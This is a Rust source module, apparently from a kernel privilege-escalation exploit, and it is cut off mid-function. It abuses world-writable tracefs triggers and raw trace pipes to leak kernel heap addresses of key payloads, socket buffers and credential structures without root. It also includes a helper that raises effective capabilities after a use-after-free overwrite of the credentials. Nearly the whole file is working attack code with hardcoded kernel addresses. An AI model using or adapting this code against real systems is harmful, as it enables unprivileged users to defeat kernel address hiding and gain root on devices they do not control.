//! Raw tracefs kmalloc address leak (port of the CVE-2026-98260 technique).
//!
//! The text trace formats pointers with %p (hashed), but the raw
//! trace_pipe_raw records carry the real values.  Shell is in the
//! readtracefs group and can read the per-CPU raw pipes; the synthetic
//! trigger file (0666) can enable kmem:kmalloc with no root.
//!
//! Record layout per 4 KiB page:
//!   +0  u64 page timestamp
//!   +8  u64 commit (bytes used)
//!   +16 ring-buffer events:
//!        u32 hdr; tl = hdr & 31, td = hdr >> 5
//!        tl == 29: total = 4 + u32(o+4)            (time extend)
//!        tl == 30: total = 8                       (time stamp)
//!        tl == 31: total = 8                       (padding)
//!        tl == 0 : total = 4 + u32(o+4), payload at o+8
//!        else    : total = 4 + tl*4,      payload at o+4
//! kmem:kmalloc payload (format file): common_type u16 @0, pid i32 @4,
//! call_site u64 @8, ptr u64 @16, bytes_req u64 @24, bytes_alloc u64 @32.

use crate::ffi::*;
use std::os::raw::{c_int, c_long, c_void};
use std::os::unix::fs::OpenOptionsExt;
use std::os::unix::io::AsRawFd;

const TR: &str = "/sys/kernel/tracing";
const PAGE: usize = 4096;
const SYS_ADD_KEY: c_long = 217;
const KEY_SPEC_PROCESS_KEYRING: c_long = -2;

fn u32le(b: &[u8], o: usize) -> u32 {
    u32::from_le_bytes([b[o], b[o + 1], b[o + 2], b[o + 3]])
}
fn u64le(b: &[u8], o: usize) -> u64 {
    u64::from_le_bytes([
        b[o],
        b[o + 1],
        b[o + 2],
        b[o + 3],
        b[o + 4],
        b[o + 5],
        b[o + 6],
        b[o + 7],
    ])
}

pub fn kmalloc_event_id() -> Option<u32> {
    std::fs::read_to_string(format!("{TR}/events/kmem/kmalloc/id"))
        .ok()?
        .trim()
        .parse()
        .ok()
}

fn trigger(cmd: &[u8]) -> bool {
    std::fs::write(format!("{TR}/events/kmem/rss_stat/trigger"), cmd).is_ok()
}

fn churn_rss() {
    // rss_stat is the only event whose synthetic trigger file is writable by
    // shell; the enable_event action only runs when rss_stat itself fires, so
    // force a few page faults / RSS changes right after arming the trigger.
    let p = unsafe {
        mmap(
            std::ptr::null_mut(),
            1 << 16,
            PROT_READ | PROT_WRITE,
            MAP_PRIVATE | MAP_ANONYMOUS,
            -1,
            0,
        )
    };
    if p as isize > 0 {
        for i in 0..16 {
            unsafe {
                *(p as *mut u8).add(i * 4096) = 1;
            }
        }
        unsafe {
            munmap(p, 1 << 16);
        }
    }
}

fn trigger_has(cmd: &str) -> bool {
    std::fs::read_to_string(format!("{TR}/events/kmem/rss_stat/trigger"))
        .map(|s| s.contains(cmd))
        .unwrap_or(false)
}

pub fn enable_event(ev: &str) -> bool {
    enable_sys("kmem", ev)
}

pub fn disable_event(ev: &str) -> bool {
    let cmd = format!("!enable_event:kmem:{ev}");
    trigger(cmd.as_bytes())
}

pub fn ensure_tracing_on() {
    let _ = std::fs::write(format!("{TR}/tracing_on"), b"1");
}

pub fn enable_sys(sys: &str, ev: &str) -> bool {
    // Clear both possible trigger forms first: the kernel rejects a new
    // enable trigger while a disable trigger for the same event is
    // registered (and vice versa), which otherwise makes this flaky.
    let _ = trigger(format!("!enable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    let cmd = format!("enable_event:{sys}:{ev}");
    let ok = trigger(cmd.as_bytes()) || trigger_has(&cmd);
    if !ok {
        return false;
    }
    churn_rss();
    for _ in 0..100 {
        match std::fs::read_to_string(format!("{TR}/events/{sys}/{ev}/enable")) {
            Ok(t) => {
                if t.trim().starts_with('1') {
                    return true;
                }
            }
            // Unreadable (SELinux enforcing) - trust the trigger write.
            Err(_) => return true,
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    false
}

pub fn force_disable_sys(sys: &str, ev: &str) -> bool {
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("!enable_event:{sys}:{ev}").as_bytes());
    let _ = trigger(format!("disable_event:{sys}:{ev}").as_bytes());
    let en = format!("{TR}/events/{sys}/{ev}/enable");
    let mut off = false;
    for _ in 0..8 {
        churn_rss();
        match std::fs::read_to_string(&en) {
            Ok(t) => {
                if t.trim_start().starts_with('0') {
                    off = true;
                    break;
                }
            }
            // Unreadable (enforcing): the disable trigger fires regardless.
            Err(_) => {
                off = true;
                break;
            }
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    let _ = trigger(format!("!disable_event:{sys}:{ev}").as_bytes());
    off
}

pub const EV_KMEM_CACHE_ALLOC: u32 = 324;
pub const EV_KMALLOC: u32 = 325;
pub const EV_KFREE: u32 = 326;
pub const EV_KMEM_CACHE_FREE: u32 = 327;
pub const EV_KFREE_SKB: u32 = 1057;
pub const EV_COPY_DGRAM: u32 = 1059;

#[derive(Clone, Copy)]
pub struct RawRec {
    pub cpu: usize,
    pub ev: u32,
    pub pid: i32,
    pub site: u64,
    pub ptr: u64,
    pub req: u64,
    /// Second u64 of the payload (p+24): kmalloc's bytes_req for kernels
    /// whose event ids differ from the g142 constants.
    pub req2: u64,
    pub alloc: u64,
    pub rx_sk: u64,
}

/// Parse a per-CPU raw trace page buffer, keeping kmem events and kfree_skb
/// in stream order (the D -> S anchor correlation needs the order).
pub fn parse_any(buf: &[u8], cpu: usize, out: &mut Vec<RawRec>) {
    let mut base = 0usize;
    while base + PAGE <= buf.len() {
        let commit = u64le(buf, base + 8) as usize;
        let mut o = base + 16;
        let end = (base + 16 + commit).min(base + PAGE);
        while o + 4 <= end {
            let hdr = u32le(buf, o);
            let tl = (hdr & 31) as usize;
            let td = hdr >> 5;
            let (total, data, poff) = match tl {
                29 => {
                    if td == 0 {
                        break;
                    }
                    (4 + u32le(buf, o + 4) as usize, false, 0)
                }
                30 => (8, false, 0),
                31 => (8, false, 0),
                0 => (4 + u32le(buf, o + 4) as usize, true, 8),
                _ => (4 + tl * 4, true, 4),
            };
            if data {
                let p = o + poff;
                if p + 24 <= end {
                    let ty = u32le(buf, p) & 0xffff;
                    match ty {
                        EV_KMALLOC | EV_KMEM_CACHE_ALLOC => {
                            if p + 40 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: u64le(buf, p + 16),
                                    req: u64le(buf, p + 24),
                                    req2: u64le(buf, p + 24),
                                    alloc: u64le(buf, p + 32),
                                    rx_sk: 0,
                                });
                            }
                        }
                        EV_KFREE | EV_KMEM_CACHE_FREE => {
                            out.push(RawRec {
                                cpu,
                                ev: ty,
                                pid: u32le(buf, p + 4) as i32,
                                site: u64le(buf, p + 8),
                                ptr: u64le(buf, p + 16),
                                req: 0,
                                req2: 0,
                                alloc: 0,
                                rx_sk: 0,
                            });
                        }
                        EV_COPY_DGRAM => {
                            if p + 20 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: 0,
                                    req: u32le(buf, p + 16) as u64,
                                    req2: 0,
                                    alloc: 0,
                                    rx_sk: 0,
                                });
                            }
                        }
                        EV_KFREE_SKB => {
                            if p + 32 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: 0,
                                    req: 0,
                                    req2: u64le(buf, p + 24),
                                    alloc: 0,
                                    rx_sk: u64le(buf, p + 24),
                                });
                            }
                        }
                        _ => {
                            // Kernel-specific event ids (6.6/6.18 differ from
                            // the g142 constants).  Keep the raw type and the
                            // stable payload words so callers can shape-match:
                            //   site = p+8, ptr = p+16, req = u32@16 (copy len),
                            //   req2 = u64@24 (kmalloc bytes_req), alloc = p+32.
                            if p + 20 <= end {
                                out.push(RawRec {
                                    cpu,
                                    ev: ty,
                                    pid: u32le(buf, p + 4) as i32,
                                    site: u64le(buf, p + 8),
                                    ptr: if p + 24 <= end { u64le(buf, p + 16) } else { 0 },
                                    req: u32le(buf, p + 16) as u64,
                                    req2: if p + 32 <= end { u64le(buf, p + 24) } else { 0 },
                                    alloc: if p + 40 <= end { u64le(buf, p + 32) } else { 0 },
                                    rx_sk: 0,
                                });
                            }
                        }
                    }
                }
            }
            if total < 4 {
                break;
            }
            o += total;
        }
        base += PAGE;
    }
}

pub fn read_all_cpus(out: &mut Vec<RawRec>) {
    read_all_cpus_cap(out, 8 << 20);
}

/// Text trace snapshot; used by the page-lifecycle diagnostic because the
/// page events' raw ids are not readable by shell.
pub fn read_trace_text() -> Option<String> {
    std::fs::read_to_string(format!("{TR}/trace")).ok()
}

/// Per-CPU text snapshot (much smaller than the global /trace file).
pub fn read_trace_text_cpu(cpu: usize) -> Option<String> {
    std::fs::read_to_string(format!("{TR}/per_cpu/cpu{cpu}/trace")).ok()
}

/// Bounded per-CPU text snapshot.  With page events enabled the trace file
/// keeps growing while it is read, so an unbounded read can chase the tail
/// indefinitely; cap it and keep whatever prefix was produced.
pub fn read_trace_text_cpu_cap(cpu: usize, max: usize) -> Option<String> {
    use std::io::Read;
    let f = std::fs::File::open(format!("{TR}/per_cpu/cpu{cpu}/trace")).ok()?;
    let mut buf: Vec<u8> = Vec::with_capacity(max.min(1 << 20));
    f.take(max as u64).read_to_end(&mut buf).ok()?;
    Some(String::from_utf8_lossy(&buf).into_owned())
}

/// Page-lifecycle diagnostic: enable kfree/kmem_cache_free and the page
/// alloc/free events through the same rss_stat trigger used by enable_sys.
pub fn page_trace_enable() -> bool {
    ensure_tracing_on();
    let mut ok = false;
    ok |= enable_sys("kmem", "kfree");
    ok |= enable_sys("kmem", "kmem_cache_free");
    ok |= enable_sys("kmem", "mm_page_free");
    ok |= enable_sys("kmem", "mm_page_free_batched");
    ok |= enable_sys("kmem", "mm_page_alloc");
    ok
}

/// Tracepoint enables are global tracefs state: once a diagnostic run has
/// enabled the page events they stay on for every later process and boot
/// session, flooding every CPU with page-event tracing (and the raw pipes
/// with records).  The chain must start from a clean slate unless the caller
/// explicitly asks for the page diagnostics.
pub fn trace_events_cleanup() {
    for ev in [
        "kfree",
        "kmem_cache_free",
        "mm_page_free",
        "mm_page_free_batched",
        "mm_page_alloc",
        "kmalloc",
        "kmem_cache_alloc",
    ] {
        let _ = force_disable_sys("kmem", ev);
    }
}

/// Deep read: keep draining each CPU until its pipe is empty.  Some events
/// (skb_copy_datagram_iovec) are flooded system-wide, so a single capped
/// read only sees the oldest backlog and misses the record we just made.
pub fn read_all_cpus_cap(out: &mut Vec<RawRec>, max_bytes: usize) -> usize {
    // The caller often pins itself (pin_cpu) before spraying; available_parallelism
    // then reflects the current affinity (1 CPU) and silently skips the other
    // CPUs' trace buffers.  Always read every possible CPU.
    let ncpu = 16usize;
    let mut total = 0usize;
    for cpu in 0..ncpu.min(16) {
        loop {
            let buf = read_cpu_raw(cpu, 1 << 20);
            if buf.is_empty() {
                break;
            }
            total += buf.len();
            parse_any(&buf, cpu, out);
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Shell-only feasibility test: capture the MSG_OOB skb's data buffer from
/// the kmalloc trace at send time, then free it and derive the sk_buff
/// address from the kfree(D) anchor in the purge stream.
pub fn tracetest() {
    ensure_tracing_on();
    let me = std::process::id() as i32;
    // Phase 1: capture the unix_sock allocations of our socketpair.
    let en = enable_sys("kmem", "kmem_cache_alloc");
    println!("[tt] kmem_cache_alloc_en={en}");
    let mut sink = Vec::new();
    read_all_cpus(&mut sink);
    let mut vp = [0i32; 2];
    let sp = unsafe { socketpair(AF_UNIX, SOCK_STREAM, 0, vp.as_mut_ptr()) };
    let mut recs = Vec::new();
    read_all_cpus(&mut recs);
    println!("[tt] socketpair_ret={sp} recs={}", recs.len());
    for r in recs.iter().filter(|r| r.pid == me).take(16) {
        println!(
            "[tt]   alloc ev={} req={} alloc={} ptr=0x{:x} site=0x{:x}",
            r.ev, r.req, r.alloc, r.ptr, r.site
        );
    }
    let _ = force_disable_sys("kmem", "kmem_cache_alloc");

    // Phase 2: send OOB, then free the queue and dump kfree_skb records.
    let a = enable_sys("skb", "kfree_skb");
    println!("[tt] kfree_skb_en={a}");
    let mut sink2 = Vec::new();
    read_all_cpus(&mut sink2);
    let ob = b'X';
    let sr = unsafe { send(vp[1], &ob as *const u8 as *const c_void, 1, MSG_OOB) };
    unsafe {
        let _ = close(vp[0]);
        let _ = close(vp[1]);
    }
    let mut recs2 = Vec::new();
    read_all_cpus(&mut recs2);
    let ks: Vec<&RawRec> = recs2.iter().filter(|r| r.ev == EV_KFREE_SKB).collect();
    println!("[tt] send_ret={sr} purge_recs={} kfree_skb={}", recs2.len(), ks.len());
    for r in ks.iter().take(12) {
        println!("[tt]   kfree_skb skbaddr=0x{:x} rx_sk=0x{:x}", r.site, r.rx_sk);
    }
    let _ = force_disable_sys("skb", "kfree_skb");
}

pub fn enable_kmalloc() -> bool {
    enable_event("kmalloc")
}
pub fn disable_kmalloc() -> bool {
    trigger(b"!enable_event:kmem:kmalloc")
}

/// Root-free hard disable of a kmem event.  The enable file itself is
/// root-only, but the rss_stat trigger file is world-writable and supports
/// the `disable_event` action: arm it and fire it with an RSS change.
pub fn force_disable_event(ev: &str) -> bool {
    let _ = trigger(format!("!enable_event:kmem:{ev}").as_bytes());
    let _ = trigger(format!("disable_event:kmem:{ev}").as_bytes());
    let en = format!("{TR}/events/kmem/{ev}/enable");
    let mut off = false;
    for _ in 0..8 {
        churn_rss();
        if let Ok(t) = std::fs::read_to_string(&en) {
            if t.trim_start().starts_with('0') {
                off = true;
                break;
            }
        }
        let ts = Timespec { sec: 0, nsec: 2_000_000 };
        unsafe { let _ = nanosleep(&ts, std::ptr::null_mut()); }
    }
    let _ = trigger(format!("!disable_event:kmem:{ev}").as_bytes());
    off
}

/// capset(effective = permitted): raising the effective set within the
/// permitted set needs no capability, so the UAF-written cap_permitted is
/// enough to gain effective caps without a separate effective write.
fn raise_effective() -> i64 {
    #[repr(C)]
    struct CapHdr { version: u32, pid: i32 }
    #[repr(C)]
    #[derive(Clone, Copy, Default)]
    struct CapData { effective: u32, permitted: u32, inheritable: u32 }
    let mut hdr = CapHdr { version: 0x2008_0522, pid: 0 };
    let mut data = [CapData::default(); 2];
    let r = unsafe {
        syscall(90 /* capget */, &mut hdr as *mut CapHdr as u64, data.as_mut_ptr() as u64)
    };
    if r != 0 {
        return r;
    }
    let mut nd = data;
    nd[0].effective = data[0].permitted;
    nd[1].effective = data[1].permitted;
    let mut hdr2 = CapHdr { version: 0x2008_0522, pid: 0 };
    unsafe { syscall(91 /* capset */, &mut hdr2 as *mut CapHdr as u64, nd.as_ptr() as u64) }
}

pub fn read_cpu_raw(cpu: usize, cap: usize) -> Vec<u8> {
    let path = format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw");
    let f = match std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(_) => return Vec::new(),
    };
    let fd = f.as_raw_fd();
    let mut out = vec![0u8; cap];
    let mut tot = 0usize;
    while tot < cap {
        let n = unsafe { read(fd, out[tot..].as_mut_ptr() as *mut c_void, cap - tot) };
        if n <= 0 {
            break;
        }
        tot += n as usize;
    }
    out.truncate(tot);
    out
}

/// Per-CPU raw-trace buffers that are allocated and faulted in once, up
/// front.  The safe gate must not take a single fresh user-page fault while
/// its critical window is open: after the release the emptied
/// skbuff_head_cache page sits on CPU0's PCP, and a GFP_HIGHUSER_MOVABLE
/// fault (which can steal UNMOVABLE PCP pages) grabs it in well under a
/// millisecond — that is what the page trace showed as `inpage=0`.
pub struct RawScratch {
    pub bufs: Vec<Vec<u8>>,
}

impl RawScratch {
    pub fn new(ncpu: usize, cap: usize) -> Self {
        let mut bufs = Vec::with_capacity(ncpu);
        for _ in 0..ncpu {
            let mut b = Vec::with_capacity(cap);
            // Touch every page so later reads cannot page-fault.
            b.resize(cap, 0);
            b.clear();
            bufs.push(b);
        }
        Self { bufs }
    }
}

/// Read up to `cap` bytes from one CPU's raw pipe into a reusable buffer.
pub(crate) fn read_cpu_raw_into(cpu: usize, cap: usize, buf: &mut Vec<u8>) -> usize {
    let path = format!("{TR}/per_cpu/cpu{cpu}/trace_pipe_raw");
    buf.clear();
    let f = match std::fs::OpenOptions::new()
        .read(true)
        .custom_flags(O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(_) => return 0,
    };
    let fd = f.as_raw_fd();
    if buf.capacity() < cap {
        buf.reserve(cap);
    }
    let ptr = buf.as_mut_ptr();
    let mut tot = 0usize;
    while tot < cap {
        let n = unsafe { read(fd, ptr.add(tot) as *mut c_void, cap - tot) };
        if n <= 0 {
            break;
        }
        tot += n as usize;
    }
    unsafe { buf.set_len(tot) };
    tot
}

/// Consume every CPU's raw trace pipe into the scratch buffers without
/// parsing.  Used to clear the ring cheaply before an attempt.
pub fn drain_all_cpus_scratch(scr: &mut RawScratch, max_bytes: usize) -> usize {
    let mut total = 0usize;
    let ncpu = scr.bufs.len().min(16);
    for cpu in 0..ncpu {
        loop {
            let got = read_cpu_raw_into(cpu, 1 << 20, &mut scr.bufs[cpu]);
            if got == 0 {
                break;
            }
            total += got;
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Drain every CPU into `out` using pre-faulted scratch buffers.
pub fn read_all_cpus_cap_scratch(
    out: &mut Vec<RawRec>,
    max_bytes: usize,
    scr: &mut RawScratch,
) -> usize {
    let mut total = 0usize;
    let ncpu = scr.bufs.len().min(16);
    for cpu in 0..ncpu {
        loop {
            let got = read_cpu_raw_into(cpu, 1 << 20, &mut scr.bufs[cpu]);
            if got == 0 {
                break;
            }
            total += got;
            parse_any(&scr.bufs[cpu][..got], cpu, out);
            if total >= max_bytes {
                return total;
            }
        }
    }
    total
}

/// Fault in the pages backing `out`'s capacity so pushes during the safe
/// gate stay allocation-free.
pub fn prefault_recs(out: &mut Vec<RawRec>, cap: usize) {
    let zero = RawRec {
        cpu: 0,
        ev: 0,
        pid: 0,
        site: 0,
        ptr: 0,
        req: 0,
        req2: 0,
        alloc: 0,
        rx_sk: 0,
    };
    let cur = out.len();
    out.resize(cap, zero);
    out.truncate(cur);
}

pub fn prefault_u64(out: &mut Vec<u64>, cap: usize) {
    let cur = out.len();
    out.resize(cap, 0);
    out.truncate(cur);
}

#[derive(Clone, Copy)]
pub struct KEvent {
    pub pid: i32,
    pub site: u64,
    pub ptr: u64,
    pub req: u64,
    pub alloc: u64,
}

pub fn parse(buf: &[u8], ev: u32, out: &mut Vec<KEvent>) {
    let mut base = 0usize;
    while base + PAGE <= buf.len() {
        let commit = u64le(buf, base + 8) as usize;
        let mut o = base + 16;
        let end = (base + 16 + commit).min(base + PAGE);
        while o + 4 <= end {
            let hdr = u32le(buf, o);
            let tl = (hdr & 31) as usize;
            let td = hdr >> 5;
            let (total, data, poff) = match tl {
                29 => {
                    if td == 0 {
                        break;
                    }
                    (4 + u32le(buf, o + 4) as usize, false, 0)
                }
                30 => (8, false, 0),
                31 => (8, false, 0),
                0 => (4 + u32le(buf, o + 4) as usize, true, 8),
                _ => (4 + tl * 4, true, 4),
            };
            if data {
                let p = o + poff;
                if p + 40 <= end {
                    let ty = u32le(buf, p) & 0xffff;
                    if ty == ev {
                        out.push(KEvent {
                            pid: u32le(buf, p + 4) as i32,
                            site: u64le(buf, p + 8),
                            ptr: u64le(buf, p + 16),
                            req: u64le(buf, p + 24),
                            alloc: u64le(buf, p + 32),
                        });
                    }
                }
            }
            if total < 4 {
                break;
            }
            o += total;
        }
        base += PAGE;
    }
}

pub fn add_key_user(desc: &str, data: &[u8]) -> Option<c_long> {
    let d = format!("{desc}\0");
    let r = unsafe {
        syscall(
            SYS_ADD_KEY,
            b"user\0".as_ptr() as c_long,
            d.as_ptr() as c_long,
            data.as_ptr() as c_long,
            data.len() as c_long,
            KEY_SPEC_PROCESS_KEYRING,
        )
    };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    if r > 0 {
        Some(r)
    } else {
        println!("[key] add_key({desc}) failed errno={e}");
        None
    }
}

/// KEYCTL_READ = 11.
pub fn keyctl_read(key: c_long, buf: &mut [u8]) -> isize {
    unsafe {
        syscall(
            219 /* keyctl */,
            11 as c_long,
            key,
            buf.as_mut_ptr() as c_long,
            buf.len() as c_long,
            0 as c_long,
        ) as isize
    }
}

/// Create a user key whose payload data is `data`, and find its payload
/// object address through the raw kmalloc records: the user_preparse
/// allocation has bytes_req = data.len() + 0x18 (struct user_key_payload).
pub fn find_payload(data: &[u8], desc: &str) -> Option<(c_long, u64)> {
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = kmalloc_event_id()?;
    let want = (data.len() + 0x18) as u64;
    if !enable_kmalloc() {
        println!("[key] trigger write failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let serial = add_key_user(desc, data)?;
    let mut found = None;
    'poll: for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid && x.req == want && x.alloc == want) {
            println!(
                "[key] payload site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            found = Some(x.ptr);
            break 'poll;
        }
    }
    let _ = disable_kmalloc();
    found.map(|p| (serial, p))
}

/// Calibration: add one user-key payload of exactly `total_sz` bytes and
/// print the raw kmalloc record (ptr) for it.
pub fn self_test(args: &[String]) {
    let mut total_sz = 0x2000usize;
    let mut i = 0;
    while i + 1 < args.len() {
        if args[i] == "--alloc" {
            total_sz = args[i + 1].parse().unwrap_or(total_sz);
        }
        i += 1;
    }
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = match kmalloc_event_id() {
        Some(v) => v,
        None => {
            println!("[tracekm] no kmalloc event id");
            return;
        }
    };
    println!("[tracekm] pid={pid} kmalloc_event_id={ev} total_sz={total_sz}");
    if !enable_kmalloc() {
        println!("[tracekm] trigger write failed");
        return;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let datalen = total_sz.saturating_sub(0x18);
    let payload = vec![0x5Au8; datalen];
    let r = unsafe {
        syscall(
            SYS_ADD_KEY,
            b"user\0".as_ptr() as c_long,
            b"ek53361-tracekm\0".as_ptr() as c_long,
            payload.as_ptr() as c_long,
            datalen as c_long,
            KEY_SPEC_PROCESS_KEYRING,
        )
    };
    let e = std::io::Error::last_os_error().raw_os_error().unwrap_or(0);
    println!("[tracekm] add_key datalen={datalen} ret={r} errno={e}");
    let mut found = false;
    for _ in 0..300 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs
            .iter()
            .filter(|x| x.pid == pid && x.alloc == total_sz as u64)
        {
            println!(
                "[tracekm] HIT site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            found = true;
        }
        if found {
            break;
        }
    }
    let _ = disable_kmalloc();
    if !found {
        println!("[tracekm] no matching record seen");
    }
    println!("[tracekm] done");
}

/// Send `data` on an AF_UNIX DGRAM socketpair (its skb head allocation is
/// kmalloc-8k when len + 0x180 <= 8192, data at object offset 0) and find
/// that head allocation's address through the raw kmalloc records.
pub fn find_skb_head(sv: &[i32; 2], data: &[u8], want_site: u64) -> Option<(u64, u64)> {
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = kmalloc_event_id()?;
    if !enable_kmalloc() {
        return None;
    }
    // Deep-drain CPU0: the kmalloc event is flooded system-wide and a shallow
    // drain leaves old 8k records (e.g. hid_allocate_device) that would be
    // mistaken for the fresh datagram buffer.
    for _ in 0..128 {
        let b = read_cpu_raw(0, 1 << 20);
        if b.is_empty() {
            break;
        }
    }
    let n = unsafe {
        send(
            sv[1],
            data.as_ptr() as *const c_void,
            data.len(),
            MSG_NOSIGNAL,
        )
    };
    if n != data.len() as isize {
        println!("[skb] send failed n={n}");
        let _ = disable_kmalloc();
        return None;
    }
    let mut found = None;
    'poll: for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs.iter().filter(|x| x.pid == pid && x.alloc == 8192) {
            if want_site != 0 && x.site != want_site {
                continue;
            }
            println!(
                "[skb] cand site=0x{:x} ptr=0x{:x} req={} alloc={}",
                x.site, x.ptr, x.req, x.alloc
            );
            if want_site != 0
                || (x.req >= data.len() as u64 && x.req <= data.len() as u64 + 0x400)
            {
                found = Some((x.ptr, x.site));
                break 'poll;
            }
        }
    }
    let _ = disable_event("kmem_cache_alloc");
    found
}

/// Send `data` on every socketpair and collect the kmalloc records at the
/// given allocation site (the skb-head path).  Returns all head addresses.
pub fn send_and_find_heads(socks: &[[i32; 2]], data: &[u8], site: u64) -> Vec<u64> {
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let ev = match kmalloc_event_id() {
        Some(e) => e,
        None => return Vec::new(),
    };
    let _ = enable_kmalloc();
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let mut sent = 0usize;
    for sv in socks {
        let n = unsafe {
            send(
                sv[1],
                data.as_ptr() as *const c_void,
                data.len(),
                MSG_NOSIGNAL,
            )
        };
        if n == data.len() as isize {
            sent += 1;
        }
    }
    let mut ptrs = Vec::new();
    for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs
            .iter()
            .filter(|x| x.pid == pid && (site == 0 || x.site == site) && x.alloc == 8192)
        {
            ptrs.push(x.ptr);
        }
        if ptrs.len() >= sent {
            break;
        }
    }
    let _ = disable_kmalloc();
    ptrs
}

/// Wait until a kmalloc record for exactly `want` shows up (the allocation
/// the caller just performed should land at that address).
pub fn wait_ptr(want: u64, ms: u64) -> Option<KEvent> {
    let ev = kmalloc_event_id()?;
    let deadline = mono_ns() + ms as i64 * 1_000_000;
    while mono_ns() < deadline {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
        parse(&buf, ev, &mut evs);
        for x in evs.iter().filter(|x| x.ptr == want) {
            return Some(*x);
        }
    }
    None
}

/// prepare_creds()+0x2c on g142 (adapted 98260 profile).  Kept as the
/// no-profile default; per-kernel values come from profile.rs.
pub const LINK_ALLOC_CRED: u64 = 0xffffffc0801935e4;

fn cred_site_match(site: u64, slide: u64) -> bool {
    let p = crate::profile::get();
    if p.cred_alloc_link != 0 {
        site == p.cred_alloc_link.wrapping_add(slide)
    } else if p.cred_site_low21 != 0 {
        (site & 0x1f_ffff) == p.cred_site_low21
    } else {
        true
    }
}

fn cred_req() -> u64 {
    crate::profile::get().cred_req
}
/// kmalloc call site of the AF_UNIX dgram data buffer (sock_alloc_send_pskb+0x6c
/// in the g142 image).  Used to filter the kmalloc-8k record so the leak never
/// picks an unrelated 8k allocation (e.g. hid_allocate_device) out of the flood.
pub const LINKED_SKBDATA: u64 = 0xffffffc080143398;

/// Force a fresh private cred (setresuid to the current uid) and leak its
/// address from the kmem_cache_alloc raw records: the prepare_creds site
/// allocates sizeof(struct cred) == 0xb8.
pub fn leak_cred(slide: u64) -> Option<(u64, u64)> {
    pin_cpu(0);
    let pid = std::process::id() as i32;
    let evid = match std::fs::read_to_string("/sys/kernel/tracing/events/kmem/kmem_cache_alloc/id")
    {
        Ok(t) => match t.trim().parse::<u32>() {
            Ok(v) => v,
            Err(_) => {
                println!("[credleak] bad kmem_cache_alloc id");
                return None;
            }
        },
        Err(_) => {
            println!("[credleak] cannot read kmem_cache_alloc id");
            return None;
        }
    };
    let p = crate::profile::get();
    let site = if p.cred_alloc_link != 0 {
        p.cred_alloc_link.wrapping_add(slide)
    } else {
        p.cred_site_low21
    };
    println!("[credleak] event={evid} want_site=0x{site:x} pid={pid}");
    if !enable_event("kmem_cache_alloc") {
        println!("[credleak] trigger write failed");
        return None;
    }
    for _ in 0..10 {
        let _ = read_cpu_raw(0, 64 * 1024);
    }
    let uid = unsafe { getuid() };
    let r = unsafe {
        syscall(
            147, /* setresuid */
            uid as c_long,
            uid as c_long,
            uid as c_long,
        )
    };
    println!(
        "[credleak] setresuid ret={r} errno={}",
        std::io::Error::last_os_error().raw_os_error().unwrap_or(0)
    );
    let mut found = None;
    for _ in 0..400 {
        let buf = read_cpu_raw(0, 512 * 1024);
        if buf.is_empty() {
            let ts = Timespec {
                sec: 0,
                nsec: 2_000_000,
            };
            unsafe {
                let _ = nanosleep(&ts, std::ptr::null_mut());
            }
            continue;
        }
        let mut evs = Vec::new();
